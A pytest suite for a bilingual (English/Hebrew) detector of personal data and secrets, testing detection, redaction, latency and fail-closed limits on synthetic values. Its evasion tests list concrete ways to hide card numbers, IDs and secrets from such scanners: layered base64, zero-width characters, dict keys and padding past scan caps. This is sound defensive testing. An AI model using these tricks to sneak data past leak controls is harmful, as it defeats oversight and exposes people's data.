"""Detector QA and bilingual evasion suite for enforcer/detectors.py.

All values are synthetic: public test card numbers, checksum-built Israeli IDs,
the ISO example IBANs, and example.com addresses. No real personal data.

The evasion tests at the end guard the fixed detector gaps 1-8. Gap 9 (Hebrew PERSON) is a strict xfail.
If Hebrew NER is added, that test XPASSes and strict mode fails the run:
remove its marker then.
"""
from __future__ import annotations

import base64
import json
import statistics
import time

import pytest

from enforcer.detectors import (
    PII_ENTITIES,
    Detector,
    valid_iban,
    valid_il_id,
    valid_luhn,
)
from enforcer.types import Finding
from parser.labels import HEADS

# --------------------------------------------------------------------------
# Synthetic values
# --------------------------------------------------------------------------


def _il_id(prefix8: str) -> str:
    """Build a 9-digit Israeli ID with a valid check digit from 8 synthetic digits."""
    for c in "0123456789":
        if valid_il_id(prefix8 + c):
            return prefix8 + c
    raise AssertionError("no check digit")  # pragma: no cover


def _bad_check_digit(value: str) -> str:
    return value[:-1] + str((int(value[-1]) + 1) % 10)


CC_VISA = "4111111111111111"            # public Visa test number, Luhn-valid
CC_VISA_SPACED = "4111 1111 1111 1111"
CC_MC_DASHED = "5555-5555-5555-4444"     # public Mastercard test number
CC_AMEX = "378282246310005"              # public Amex test number
CC_BAD = "4111111111111112"              # Luhn-invalid
ORDER_NO = "1234567812345678"            # 16 digits, Luhn-invalid

IL_ID = _il_id("12345678")              # 123456782
IL_ID_2 = _il_id("20000000")
IL_ID_BAD = _bad_check_digit(IL_ID)

IBAN_GB = "GB82 WEST 1234 5698 7654 32"  # ISO 13616 documentation example
IBAN_IL = "IL620108000000099999999"      # synthetic, mod-97 valid
IBAN_BAD = "GB82 WEST 1234 5698 7654 33"

EMAIL = "dana.cohen@example.com"
EMAIL_IL = "noa@example.co.il"

RAW_SECRETS = [CC_VISA, CC_VISA_SPACED, CC_MC_DASHED, CC_AMEX, IL_ID, IBAN_GB,
               IBAN_IL, EMAIL, EMAIL_IL]


def b64(s: str) -> str:
    return base64.b64encode(s.encode("utf-8")).decode("ascii")


# --------------------------------------------------------------------------
# Fixtures
# --------------------------------------------------------------------------


@pytest.fixture(scope="module")
def presidio_det() -> Detector:
    det = Detector(use_presidio=True)
    if det.backend != "spacy":
        pytest.skip("en_core_web_sm not available")
    return det


@pytest.fixture(scope="module")
def regex_det() -> Detector:
    det = Detector(use_presidio=False)
    assert det.backend == "regex"
    return det


@pytest.fixture(params=["spacy", "regex"])
def det(request, presidio_det_lazy) -> Detector:
    return presidio_det_lazy(request.param)


@pytest.fixture(scope="module")
def presidio_det_lazy():
    cache: dict[str, Detector] = {}

    def get(kind: str) -> Detector:
        if kind not in cache:
            cache[kind] = Detector(use_presidio=(kind == "spacy"))
        d = cache[kind]
        if kind == "spacy" and d.backend != "spacy":
            pytest.skip("en_core_web_sm not available")
        return d

    return get


def entities(findings: list[Finding]) -> set[str]:
    return {f.entity for f in findings}


def scan_text(det: Detector, text: str, ents: list[str], custom: str | None = None):
    return det.scan({"text": text}, ents, custom)


# --------------------------------------------------------------------------
# Contract
# --------------------------------------------------------------------------


def test_pii_union_matches_label_contract():
    """PII expands to every concrete entity in parser/labels.py except PII and OTHER."""
    concrete = set(HEADS["entity"]) - {"PII", "OTHER"}
    assert set(PII_ENTITIES) == concrete


def test_backends_report_their_name(presidio_det, regex_det):
    assert presidio_det.backend == "spacy"
    assert regex_det.backend == "regex"


# --------------------------------------------------------------------------
# Checksum validators
# --------------------------------------------------------------------------


@pytest.mark.parametrize("num", [CC_VISA, "5555555555554444", CC_AMEX, "6011111111111117"])
def test_luhn_accepts_test_cards(num):
    assert valid_luhn(num)


@pytest.mark.parametrize("num", [CC_BAD, ORDER_NO, "0" * 16, "411111111111", "4" * 20, "4111x11111111111"])
def test_luhn_rejects(num):
    assert not valid_luhn(num)


def test_il_id_checksum():
    assert valid_il_id(IL_ID) and valid_il_id(IL_ID_2)
    assert valid_il_id(f"{IL_ID[:8]}-{IL_ID[8]}")
    assert not valid_il_id(IL_ID_BAD)
    assert not valid_il_id("000000000")
    assert not valid_il_id("12345678")      # 8 digits
    assert not valid_il_id("1234567890")    # 10 digits


def test_iban_checksum():
    assert valid_iban(IBAN_GB) and valid_iban(IBAN_IL)
    assert not valid_iban(IBAN_BAD)
    assert not valid_iban("XX00")


# --------------------------------------------------------------------------
# 1. Entity classes, both backends
# --------------------------------------------------------------------------

POSITIVE = [
    ("CREDIT_CARD", f"charge card {CC_VISA} now"),
    ("CREDIT_CARD", f"card: {CC_VISA_SPACED}"),
    ("CREDIT_CARD", f"mc {CC_MC_DASHED}"),
    ("CREDIT_CARD", f"amex {CC_AMEX}"),
    ("CREDIT_CARD", f"חייב את הכרטיס {CC_VISA}"),
    ("IL_ID", f"ת.ז. {IL_ID}"),
    ("IL_ID", f"Teudat Zehut {IL_ID[:8]}-{IL_ID[8]}"),
    ("IL_ID", f"מספר זהות: {IL_ID_2}"),
    ("IBAN_CODE", f"wire to {IBAN_GB}"),
    ("IBAN_CODE", f"העבר ל-{IBAN_IL}"),
    ("EMAIL_ADDRESS", f"mail {EMAIL}"),
    ("EMAIL_ADDRESS", f"שלח ל-{EMAIL_IL} מחר"),
    ("PHONE_NUMBER", "call 054-123-4567"),
    ("PHONE_NUMBER", "התקשר 0541234567"),
    ("PHONE_NUMBER", "call +972-54-123-4567"),
    ("PHONE_NUMBER", "call +972541234567"),
    ("PHONE_NUMBER", "משרד: 03-555-0147"),
    ("PHONE_NUMBER", "call (212) 555-0147"),
    ("HOME_ADDRESS", "ship to 221 Baker Street, Apt 4"),
    ("HOME_ADDRESS", "she lives at 12 Oak Ave"),
    ("HOME_ADDRESS", "גר ברחוב הרצל 12 דירה 3"),
    ("HOME_ADDRESS", "הכתובת: רחוב הרצל 12, תל אביב"),
    ("HOME_ADDRESS", "שדרות רוטשילד 45"),
    ("HOME_ADDRESS", "Qdude lives on ney york at 14 street aparment number 8."),
    ("HOME_ADDRESS", "he lives on 14th Street, Apt #4B"),
    ("HOME_ADDRESS", "deliver to 5th Avenue"),
    ("HOME_ADDRESS", "apartment number 8"),
    ("HOME_ADDRESS", "flat 12B"),
    ("HOME_ADDRESS", "hi you can meet me at kaplan streeet number 14."),
    ("HOME_ADDRESS", "meet me at Kaplan Street 14"),
    ("HOME_ADDRESS", "Herzl St. 12, Apt 3"),
    ("HOME_ADDRESS", "Rothschild Blvd 45"),
    ("HOME_ADDRESS", "רחוב קפלן מספר 14"),
    ("HOME_ADDRESS", "גר בדירה 8"),
]


@pytest.mark.parametrize("entity,text", POSITIVE, ids=[f"{e}-{i}" for i, (e, _) in enumerate(POSITIVE)])
def test_detects_structured_entity(det, entity, text):
    found = scan_text(det, text, [entity])
    assert entity in entities(found), found
    for f in found:
        assert f.entity == entity       # nothing outside the requested targets


NEGATIVE = [
    ("CREDIT_CARD", f"card {CC_BAD}"),
    ("CREDIT_CARD", f"order {ORDER_NO}"),
    ("CREDIT_CARD", "ts=1700000000006"),
    ("IL_ID", f"ת.ז. {IL_ID_BAD}"),
    ("IL_ID", "zip 1234567"),
    ("IL_ID", f"card {CC_VISA}"),           # 16 digits must not yield a 9-digit ID
    ("IBAN_CODE", f"wire to {IBAN_BAD}"),
    ("EMAIL_ADDRESS", "write to dana at example"),
    ("PHONE_NUMBER", "version 1.2.3 build 20241105"),
    ("PHONE_NUMBER", f"ID {IL_ID}"),
    ("HOME_ADDRESS", "meet me on the street later"),
    ("HOME_ADDRESS", "רחוב ללא מספר"),
    ("HOME_ADDRESS", "our office is in New York"),
    ("HOME_ADDRESS", "Invoice 2026-12-17 qty 25 unit 40 total 1000 confirmed."),
    ("HOME_ADDRESS", "3 ways to improve latency"),
    ("HOME_ADDRESS", "plug in hard drive 2"),
    ("HOME_ADDRESS", "copy files to usb drive 3"),
    ("HOME_ADDRESS", "Threat intel alert: APT28 targeted our VPN gateway."),
    ("HOME_ADDRESS", "IOCs attributed to APT29 and Cozy Bear."),
    ("HOME_ADDRESS", "We charge a flat 5% processing fee on international wires."),
    ("HOME_ADDRESS", "Billing is a flat 100 USD per month."),
    ("HOME_ADDRESS", "Set tensor flat0 to zero before reshaping."),
    ("HOME_ADDRESS", "Upstream returned error st500 during checkout."),
    ("HOME_ADDRESS", "Restart cluster node rd1 after patching."),
    ("HOME_ADDRESS", "Scale deployment ct4 to 3 replicas."),
    ("HOME_ADDRESS", "Mount the 2nd drive on /mnt/backup."),
]


@pytest.mark.parametrize("entity,text", NEGATIVE, ids=[f"{e}-{i}" for i, (e, _) in enumerate(NEGATIVE)])
def test_rejects_lookalikes(det, entity, text):
    assert entity not in entities(scan_text(det, text, [entity]))


def test_person_and_location_presidio(presidio_det):
    assert "PERSON" in entities(scan_text(presidio_det, "Meeting with John Smith tomorrow", ["PERSON"]))
    assert "LOCATION" in entities(scan_text(presidio_det, "Flight to Paris on Monday", ["LOCATION"]))


@pytest.mark.parametrize(
    "text",
    [
        "Qdude lives in New York.",
        "The account holder resides in Haifa.",
        "Dana is living near Tel Aviv.",
        "His home is in Beer Sheva.",
        "Customer address: Herzliya Pituach, Israel.",
        "I live in Brooklyn, come by tonight.",
    ],
)
def test_home_address_presidio_residential_location_positive(presidio_det, text):
    found = scan_text(presidio_det, text, ["HOME_ADDRESS"])
    assert "HOME_ADDRESS" in entities(found), found


@pytest.mark.parametrize(
    "text",
    [
        "Our Tel Aviv branch is open until 17:00.",
        "Our office is in New York.",
        "Wire fee for Europe is $15.",
        "We are running a live demo in Berlin tomorrow.",
        "Watch the live stream from London at 14:00.",
        "Updated the home page for US retail users.",
        "Contact the home office in Zurich for compliance.",
        "My email address is alice@example.com from London.",
        "The server IP address is 10.0.0.1 in Frankfurt.",
        "What we need to address is Europe's latency budget.",
        "The billing microservice lives in Frankfurt.",
        "The primary Postgres database resides in Virginia.",
        "Our corporate office address: Berlin.",
        "My address is confidential. Later we have a conference in London.",
        "The IPv4 address is 10.0.0.1 in Frankfurt.",
        "The API endpoint lives in Frankfurt.",
        "All logs reside in Frankfurt.",
    ],
)
def test_home_address_presidio_business_location_negative(presidio_det, text):
    found = scan_text(presidio_det, text, ["HOME_ADDRESS"])
    assert "HOME_ADDRESS" not in entities(found), found


def test_person_and_location_regex_fallback_is_silent(regex_det):
    """Regex fallback has no NER: it reports nothing for PERSON/LOCATION (documented limitation)."""
    assert scan_text(regex_det, "Meeting with John Smith in Paris", ["PERSON", "LOCATION"]) == []


def test_only_requested_entities_are_reported(det):
    text = f"{EMAIL} {CC_VISA} 054-123-4567"
    assert entities(scan_text(det, text, ["EMAIL_ADDRESS"])) == {"EMAIL_ADDRESS"}
    assert scan_text(det, text, []) == []


def test_pii_union_expands(det):
    text = f"contact {EMAIL}, card {CC_VISA}, ID {IL_ID}, phone 052-765-4321, IBAN {IBAN_IL}"
    got = entities(scan_text(det, text, ["PII"]))
    assert {"EMAIL_ADDRESS", "CREDIT_CARD", "IL_ID", "PHONE_NUMBER", "IBAN_CODE"} <= got
    assert "PII" not in got and "OTHER" not in got


@pytest.mark.parametrize("text", [
    "Please summarize the quarterly report.",
    "build 2024-11-05 version 3.14.159",
    "תסכם בבקשה את הדוח הרבעוני",
])
def test_pii_union_clean_text(det, text):
    assert entities(scan_text(det, text, ["PII"])) <= {"PERSON", "LOCATION"}


def test_pii_union_hebrew(det):
    got = entities(scan_text(det, f"הטלפון של דנה 052-765-4321 ות.ז. {IL_ID}", ["PII"]))
    assert {"PHONE_NUMBER", "IL_ID"} <= got


# --- OTHER / custom_value -------------------------------------------------

OTHER_HITS = [
    ("here is the Project Falcon roadmap", "the Project Falcon roadmap"),
    ("PROJECT FALCON plan attached", "project falcon"),
    ("attached: customer list.csv", "my customer list"),
    ("attached: our salary spreadsheet", "the salary spreadsheet"),
    ("מצרף את רשימת הלקוחות המלאה", "רשימת הלקוחות"),
    ("מצרף את הסיסמאות של השרת", "סיסמאות"),
    ("Here is the roadmap of פרויקט פלקון", "פרויקט פלקון"),
]


@pytest.mark.parametrize("text,custom", OTHER_HITS)
def test_other_custom_value(det, text, custom):
    found = scan_text(det, text, ["OTHER"], custom)
    assert entities(found) == {"OTHER"}
    assert all(f.redacted == "[REDACTED:OTHER]" for f in found)


SECRET_HITS = [
    ("key sk-abcdefghijklmnopqrstuvwx", "API keys"),
    ("AKIAABCDEFGHIJKLMNOP", "AWS secrets"),
    ("ghp_" + "a" * 36, "tokens"),
    ("-----BEGIN RSA PRIVATE KEY-----\nMIIB", "private keys"),
    ("password=Hunter2xyz", "passwords"),
    ("api_key: 'abcd1234efgh'", "credentials"),
    ("password=Hunter2xyz", "סיסמאות"),
    ("token=abcdef123456", "מפתחות API"),
]


@pytest.mark.parametrize("text,custom", SECRET_HITS)
def test_other_secret_patterns(det, text, custom):
    assert "OTHER" in entities(scan_text(det, text, ["OTHER"], custom))


def test_other_needs_custom_value(det):
    assert scan_text(det, "the Project Falcon roadmap", ["OTHER"]) == []
    assert scan_text(det, "the Project Falcon roadmap", ["OTHER"], "   ") == []


def test_other_ignores_unrelated_text(det):
    assert scan_text(det, "lunch menu for Tuesday", ["OTHER"], "the Project Falcon roadmap") == []
    # A secret-looking value only counts when the rule protects secrets.
    assert scan_text(det, "sk-abcdefghijklmnopqrstuvwx", ["OTHER"], "customer list") == []


def test_other_and_pii_together(det):
    found = scan_text(det, f"roadmap of Project Falcon to {EMAIL}", ["EMAIL_ADDRESS", "OTHER"], "Project Falcon")
    assert entities(found) == {"EMAIL_ADDRESS", "OTHER"}


# --------------------------------------------------------------------------
# 2. Adversarial evasion
# --------------------------------------------------------------------------


def test_deeply_nested_dicts_and_lists(det):
    args = {"a": {"b": [{"c": ["noise", {"d": f"card {CC_VISA}"}]}]}}
    found = det.scan(args, ["CREDIT_CARD"])
    assert [(f.entity, f.field) for f in found] == [("CREDIT_CARD", "a.b[0].c[1].d")]


def test_ten_levels_of_lists(det):
    payload: object = {"x": EMAIL}
    for _ in range(10):
        payload = [payload]
    found = det.scan({"a": payload}, ["EMAIL_ADDRESS"])
    assert entities(found) == {"EMAIL_ADDRESS"}
    assert found[0].field == "a" + "[0]" * 10 + ".x"


def test_tuple_values(det):
    assert entities(det.scan({"a": ("x", EMAIL)}, ["EMAIL_ADDRESS"])) == {"EMAIL_ADDRESS"}


def test_pii_spread_across_fields(det):
    args = {"to": EMAIL, "body": {"lines": ["hi", f"ID {IL_ID}"]}, "cc": [f"card {CC_VISA}"]}
    found = det.scan(args, ["PII"])
    by_field = {(f.entity, f.field) for f in found}
    assert ("EMAIL_ADDRESS", "to") in by_field
    assert ("IL_ID", "body.lines[1]") in by_field
    assert ("CREDIT_CARD", "cc[0]") in by_field


def test_json_string_inside_arg(det):
    inner = json.dumps({"payment": {"card": CC_VISA}})
    assert "CREDIT_CARD" in entities(det.scan({"body": inner}, ["CREDIT_CARD"]))


@pytest.mark.parametrize("plain,entity", [
    (f"card {CC_VISA}", "CREDIT_CARD"),
    (CC_VISA, "CREDIT_CARD"),
    (f"id {IL_ID}", "IL_ID"),
    (IL_ID, "IL_ID"),
    (f"ת.ז. {IL_ID}", "IL_ID"),
    (EMAIL, "EMAIL_ADDRESS"),
    (f"iban {IBAN_IL}", "IBAN_CODE"),
])
def test_base64_encoded_pii(det, plain, entity):
    found = det.scan({"blob": f"payload {b64(plain)} end"}, [entity])
    hits = [f for f in found if f.entity == entity]
    assert hits, found
    assert any(f.via == "base64" and f.field == "blob(base64)" for f in hits)


def test_base64_inside_nested_structure(det):
    args = {"files": [{"name": "a.txt", "content": b64(f"customer card {CC_VISA}")}]}
    found = det.scan(args, ["PII"])
    assert ("CREDIT_CARD", "files[0].content(base64)") in {(f.entity, f.field) for f in found}


def test_base64_of_custom_value(det):
    found = det.scan({"blob": b64("the Project Falcon roadmap v2")}, ["OTHER"], "Project Falcon")
    assert any(f.entity == "OTHER" and f.via == "base64" for f in found)


def test_base64_noise_is_not_pii(det):
    # Binary base64 emits honest OPAQUE_BINARY (never forged PII entities).
    noise = base64.b64encode(bytes(range(200, 248))).decode()
    hits = det.scan({"blob": noise}, ["PII"])
    assert entities(hits) == {"OPAQUE_BINARY"}
    assert all(f.via == "opaque_binary_payload" and f.redacted == "[REDACTED:OPAQUE_BINARY]" for f in hits)


def test_fullwidth_digits_card(det):
    assert "CREDIT_CARD" in entities(scan_text(det, "４１１１１１１１１１１１１１１１", ["CREDIT_CARD"]))


def test_hebrew_and_english_mixed_payload(det):
    text = f"שלום, הכרטיס שלי {CC_VISA_SPACED} and my email is {EMAIL}, טלפון 054-123-4567"
    got = entities(scan_text(det, text, ["PII"]))
    assert {"CREDIT_CARD", "EMAIL_ADDRESS", "PHONE_NUMBER"} <= got


# --------------------------------------------------------------------------
# 3. Redaction guarantee
# --------------------------------------------------------------------------


def _all_findings(det: Detector) -> list[Finding]:
    args = {
        "plain": " ".join(RAW_SECRETS),
        "nested": [{"deep": {"x": f"ת.ז. {IL_ID} כרטיס {CC_MC_DASHED}"}}],
        "b64": b64(f"{CC_VISA} {IL_ID} {EMAIL}"),
        "secret": "password=Hunter2xyz sk-abcdefghijklmnopqrstuvwx",
        "custom": "the Project Falcon roadmap",
    }
    return det.scan(args, ["PII", "OTHER"], "Project Falcon")


def test_redaction_never_leaks_raw_values(det):
    found = _all_findings(det)
    assert {"CREDIT_CARD", "IL_ID", "EMAIL_ADDRESS", "IBAN_CODE", "OTHER"} <= entities(found)
    dumped = json.dumps([f.model_dump() for f in found], ensure_ascii=False)
    for raw in RAW_SECRETS + ["Hunter2xyz", "sk-abcdefghijklmnopqrstuvwx", "Project Falcon",
                              CC_VISA.replace(" ", ""), IL_ID[:8]]:
        assert raw not in dumped, raw
    for f in found:
        assert f.redacted == f"[REDACTED:{f.entity}]"
        assert not any(ch.isdigit() for ch in f.redacted)


def test_findings_are_valid_models(det):
    for f in _all_findings(det):
        assert isinstance(f, Finding)
        assert 0.0 <= f.score <= 1.0
        assert (
            f.via in {"regex", "custom", "base64"}
            or f.via.startswith("spacy:")
        )
        Finding.model_validate(f.model_dump())


def test_dedup_one_finding_per_entity_field_via(det):
    found = scan_text(det, f"{CC_VISA} and {CC_AMEX} and {CC_MC_DASHED}", ["CREDIT_CARD"])
    keys = [(f.entity, f.field, f.via) for f in found]
    assert len(keys) == len(set(keys)) and len(keys) >= 1


def test_scan_does_not_mutate_args(det):
    args = {"a": [EMAIL, {"b": CC_VISA}]}
    snapshot = json.dumps(args)
    det.scan(args, ["PII"])
    assert json.dumps(args) == snapshot


def test_empty_and_odd_inputs(det):
    assert det.scan({}, ["PII"]) == []
    assert det.scan({"a": "", "b": "   ", "c": None, "d": True}, ["PII"]) == []
    assert det.scan({"a": "hello"}, ["PII", "OTHER"], None) == []


# --------------------------------------------------------------------------
# 4. Backend parity on structured entities
# --------------------------------------------------------------------------

STRUCTURED = {"CREDIT_CARD", "IL_ID", "IBAN_CODE", "EMAIL_ADDRESS", "PHONE_NUMBER", "HOME_ADDRESS"}


@pytest.mark.parametrize("entity,text", POSITIVE + NEGATIVE)
def test_backends_agree_on_structured(presidio_det, regex_det, entity, text):
    a = entities(scan_text(presidio_det, text, [entity])) & STRUCTURED
    b = entities(scan_text(regex_det, text, [entity])) & STRUCTURED
    assert a == b


# --------------------------------------------------------------------------
# 5. CPU latency
# --------------------------------------------------------------------------

LATENCY_ARGS = {
    "to": EMAIL,
    "subject": "Quarterly numbers",
    "body": f"Hi, card {CC_VISA_SPACED}, ת.ז. {IL_ID}, phone 054-123-4567, "
            f"address רחוב הרצל 12. Attachment: {b64('the Project Falcon roadmap')}",
    "attachments": [{"name": "a.txt", "content": "Meeting with John Smith in Paris"}],
}


@pytest.mark.parametrize("kind", ["spacy", "regex"])
def test_warm_scan_latency_under_50ms(presidio_det_lazy, kind):
    det = presidio_det_lazy(kind)
    for _ in range(3):
        det.scan(LATENCY_ARGS, ["PII", "OTHER"], "Project Falcon")
    times = []
    for _ in range(15):
        t0 = time.perf_counter()
        det.scan(LATENCY_ARGS, ["PII", "OTHER"], "Project Falcon")
        times.append((time.perf_counter() - t0) * 1000)
    assert statistics.median(times) < 50, times


# --------------------------------------------------------------------------
# Evasion regressions: gaps 1-8 reported to the lead and fixed in detectors.py.
# Gap 9 (Hebrew PERSON) stays a strict xfail as an offline limitation.
# --------------------------------------------------------------------------

GAP = pytest.mark.xfail(strict=True, reason="offline limitation: no Hebrew NER model")


def test_evasion_numeric_scalar_values(det):
    """Non-string JSON scalars are skipped: {"card": 4111111111111111} passes."""
    assert "CREDIT_CARD" in entities(det.scan({"card": int(CC_VISA)}, ["CREDIT_CARD"]))


def test_evasion_dict_keys(det):
    """Dict keys are never scanned: PII can travel as a key."""
    assert "EMAIL_ADDRESS" in entities(det.scan({EMAIL: "x"}, ["EMAIL_ADDRESS"]))


def test_evasion_bytes_values(det):
    assert "EMAIL_ADDRESS" in entities(det.scan({"a": EMAIL.encode()}, ["EMAIL_ADDRESS"]))


def test_evasion_padding_past_max_strings(det):
    """Only the first 128 strings are scanned: 200 junk fields hide the PII."""
    args = {**{f"k{i}": "x" for i in range(200)}, "z": EMAIL}
    assert "EMAIL_ADDRESS" in entities(det.scan(args, ["EMAIL_ADDRESS"]))


def test_evasion_padding_past_max_str_len(det):
    """Strings are cut at 8000 chars: PII after the cut is never seen."""
    assert "EMAIL_ADDRESS" in entities(scan_text(det, "a " * 5000 + EMAIL, ["EMAIL_ADDRESS"]))


def test_evasion_unpadded_base64(det):
    tok = b64(f"cc {CC_VISA}").rstrip("=")
    assert "CREDIT_CARD" in entities(det.scan({"b": tok}, ["CREDIT_CARD"]))


def test_evasion_urlsafe_base64(det):
    tok = base64.urlsafe_b64encode(f"card>>{CC_VISA}??".encode()).decode()
    assert "-" in tok and "_" in tok      # really uses the URL-safe alphabet
    assert "CREDIT_CARD" in entities(det.scan({"b": tok}, ["CREDIT_CARD"]))


def test_evasion_double_base64(det):
    assert "CREDIT_CARD" in entities(det.scan({"b": b64(b64(CC_VISA))}, ["CREDIT_CARD"]))


@pytest.mark.parametrize("text", [
    "4111.1111.1111.1111",
    "4111​1111​1111​1111",
    "4111/1111/1111/1111",
])
def test_evasion_card_separators(det, text):
    assert "CREDIT_CARD" in entities(scan_text(det, text, ["CREDIT_CARD"]))


def test_evasion_zero_width_in_email(det):
    assert "EMAIL_ADDRESS" in entities(scan_text(det, "dana​@example.com", ["EMAIL_ADDRESS"]))


def test_evasion_hebrew_custom_value_article(det):
    """Rule says "רשימת הלקוחות"; text drops the article ה and is missed."""
    assert "OTHER" in entities(scan_text(det, "מצרף רשימת לקוחות", ["OTHER"], "רשימת הלקוחות"))


@GAP
def test_gap_hebrew_person_name(presidio_det):
    """en_core_web_sm has no Hebrew NER: Hebrew names are not PERSON."""
    assert "PERSON" in entities(scan_text(presidio_det, "פגישה עם דנה כהן מחר", ["PERSON"]))


# --------------------------------------------------------------------------
# Regressions for the second round of fixes: fail-closed limits, key-path
# redaction, padded-payload latency, no NER on dict keys.
# --------------------------------------------------------------------------


def test_fail_closed_when_item_cap_exceeded(det):
    """Over the item cap, clean junk fails closed with honest PAYLOAD_LIMIT_EXCEEDED (never forged PII)."""
    for ents in (["IL_ID"], ["EMAIL_ADDRESS", "IL_ID"], ["PII"])[: 3 if det.backend == "regex" else 1]:
        found = det.scan({f"k{i}": "x" for i in range(5000)}, ents)
        assert entities(found) == {"PAYLOAD_LIMIT_EXCEEDED"}, (ents, found)
    assert all(f.redacted == "[REDACTED:PAYLOAD_LIMIT_EXCEEDED]" for f in found)


def test_no_fail_closed_below_cap(det):
    assert det.scan({f"k{i}": "hello world" for i in range(200)}, sorted(STRUCTURED)) == []
    assert det.scan({"t": "hello world " * 2000}, ["PII"]) == []


def test_card_across_chunk_boundary(det):
    assert "CREDIT_CARD" in entities(scan_text(det, "a" * 3990 + " " + CC_VISA_SPACED, ["CREDIT_CARD"]))


def test_numeric_scalars_bool_and_small_numbers_are_clean(det):
    assert det.scan({"n": 5, "f": 3.14, "b": True, "z": None}, ["PII"]) == []




def test_evasion_raw_dict_key_leaks_into_field_path(det):
    """A PII dict key must not appear in Finding.field of nested findings (audit log leak)."""
    found = det.scan({EMAIL: f"card {CC_VISA}", CC_VISA: {"x": EMAIL}}, ["PII"])
    assert found
    dumped = json.dumps([f.model_dump() for f in found])
    assert EMAIL not in dumped and CC_VISA not in dumped


def test_evasion_very_long_string_fails_open(det):
    """Past MAX_CHUNKS_PER_FIELD (~128k chars) fails closed with PAYLOAD_LIMIT_EXCEEDED."""
    assert "PAYLOAD_LIMIT_EXCEEDED" in entities(scan_text(det, "a " * 100_000 + EMAIL, ["EMAIL_ADDRESS"]))


def test_evasion_ner_false_positive_on_dict_keys(presidio_det):
    """spaCy tags short keys such as "k2" as PERSON once keys are scanned."""
    assert presidio_det.scan({f"k{i}": "hello world" for i in range(50)}, ["PERSON", "LOCATION"]) == []


def test_evasion_padded_payload_latency(presidio_det):
    """5000 junk keys run spaCy on 2048 items (~13 s): CPU exhaustion. Budget: 1 s."""
    t0 = time.perf_counter()
    presidio_det.scan({f"k{i}": "x" for i in range(5000)}, ["PII"])
    assert time.perf_counter() - t0 < 1.0


# --------------------------------------------------------------------------
# Per-language NER packs (de / fr / es / ru spaCy), loaded only when enabled
# --------------------------------------------------------------------------

import importlib.util  # noqa: E402
import subprocess  # noqa: E402
import sys  # noqa: E402
from pathlib import Path  # noqa: E402

from enforcer.detectors import SPACY_LANG_MODELS, installed_ner_models, resolve_enabled_langs  # noqa: E402

ALL_LANGS = {"en", "he", "de", "fr", "es", "ru"}
NER_EXAMPLES = {  # synthetic names and cities
    "de": ("Herr Hans Müller aus München", ["Hans Müller", "Müller", "München"]),
    "fr": ("Jean Dupont à Lyon", ["Jean Dupont", "Dupont", "Lyon"]),
    "es": ("Carlos García en Madrid", ["Carlos García", "García", "Madrid"]),  # the router says 'en' here
    "ru": ("Иван Петров из Москвы", ["Иван Петров", "Петров", "Москвы"]),
}
REPO = Path(__file__).resolve().parents[1]


def _installed(lang: str) -> bool:
    return importlib.util.find_spec(SPACY_LANG_MODELS[lang]) is not None


@pytest.fixture(scope="module")
def multi_det() -> Detector:
    return Detector(use_presidio=False, enabled_langs=ALL_LANGS)


def test_installed_ner_models_matches_find_spec():
    got = installed_ner_models()
    assert set(got) == {"en", "de", "fr", "es", "ru", "he", "ar"}
    assert got["he"] is False and got["ar"] is False  # no small official spaCy NER model: documented residual
    for lang, pkg in SPACY_LANG_MODELS.items():
        assert got[lang] is (importlib.util.find_spec(pkg) is not None)


def _fresh_python(code: str) -> str:
    out = subprocess.run([sys.executable, "-c", code], cwd=REPO, capture_output=True, text=True, timeout=180,
                         env={**__import__("os").environ, "PYTHONPATH": str(REPO)})
    assert out.returncode == 0, out.stderr[-2000:]
    return out.stdout.strip().splitlines()[-1]


def test_installed_ner_models_loads_nothing():
    code = ("import sys; from enforcer.detectors import installed_ner_models, SPACY_LANG_MODELS; installed_ner_models(); "
            "print(sorted(p for p in list(SPACY_LANG_MODELS.values()) + ['spacy'] if p in sys.modules))")
    assert _fresh_python(code) == "[]"


def test_disabled_languages_never_load_a_model():
    """en/he only: German/French/Spanish/Russian text never imports a spaCy pack, even if it is installed."""
    texts = [t for t, _ in NER_EXAMPLES.values()]
    code = ("import sys; from enforcer.detectors import Detector, SPACY_LANG_MODELS; "
            "d = Detector(use_presidio=False, enabled_langs={'en', 'he'}); "
            f"[d.scan({{'body': t}}, ['PII']) for t in {texts!r}]; "
            "print(sorted(d.loaded_ner_langs), sorted(p for p in SPACY_LANG_MODELS.values() if p in sys.modules))")
    assert _fresh_python(code) == "[] []"


def test_enabled_langs_resolution(tmp_path, monkeypatch):
    assert resolve_enabled_langs({"de"}) == {"en", "he", "de"}
    monkeypatch.setenv("PARSER_ENABLED_LANGS", "ru, fr")
    assert resolve_enabled_langs() == {"en", "he", "ru", "fr"}
    monkeypatch.delenv("PARSER_ENABLED_LANGS")
    cfg = tmp_path / "lang_config.json"
    monkeypatch.setenv("PARSER_LANG_CONFIG", str(cfg))
    assert resolve_enabled_langs() == {"en", "he"}  # no config file: core only
    cfg.write_text('{"enabled": ["en", "he", "es"], "pruned": false}', encoding="utf-8")
    assert resolve_enabled_langs() == {"en", "he", "es"}
    cfg.write_text("not json", encoding="utf-8")
    assert resolve_enabled_langs() == {"en", "he"}  # unreadable config never enables a pack


@pytest.mark.parametrize("lang", sorted(NER_EXAMPLES))
def test_language_pack_ner_detects_person_and_location(multi_det, lang):
    if not _installed(lang):
        pytest.skip(f"{SPACY_LANG_MODELS[lang]} not installed")
    text, raw = NER_EXAMPLES[lang]
    found = multi_det.scan({"body": text}, ["PERSON", "LOCATION"])
    spacy_hits = [f for f in found if f.via == f"spacy:{lang}"]
    assert {f.entity for f in spacy_hits} == {"PERSON", "LOCATION"}, found
    dumped = json.dumps([f.model_dump() for f in found], ensure_ascii=False)
    assert not any(name in dumped for name in raw)
    assert all(f.redacted == f"[REDACTED:{f.entity}]" for f in found)
    assert lang in multi_det.loaded_ner_langs


@pytest.mark.parametrize("lang", sorted(NER_EXAMPLES))
def test_language_pack_ner_via_pii_union_and_presidio(presidio_det, lang):
    if not _installed(lang):
        pytest.skip(f"{SPACY_LANG_MODELS[lang]} not installed")
    det = Detector(use_presidio=True, enabled_langs=ALL_LANGS)
    found = det.scan({"msg": {"text": NER_EXAMPLES[lang][0]}}, ["PII"])
    assert {"PERSON", "LOCATION"} <= {f.entity for f in found if f.via == f"spacy:{lang}"}
    assert all(f.field == "msg.text" for f in found if f.via.startswith("spacy:"))


def test_language_pack_ner_off_for_keys_and_unrequested_entities(multi_det):
    if not _installed("de"):
        pytest.skip("de_core_news_sm not installed")
    assert multi_det.scan({"Herr Hans Müller aus München": "x"}, ["PERSON", "LOCATION"]) == []  # keys skip NER
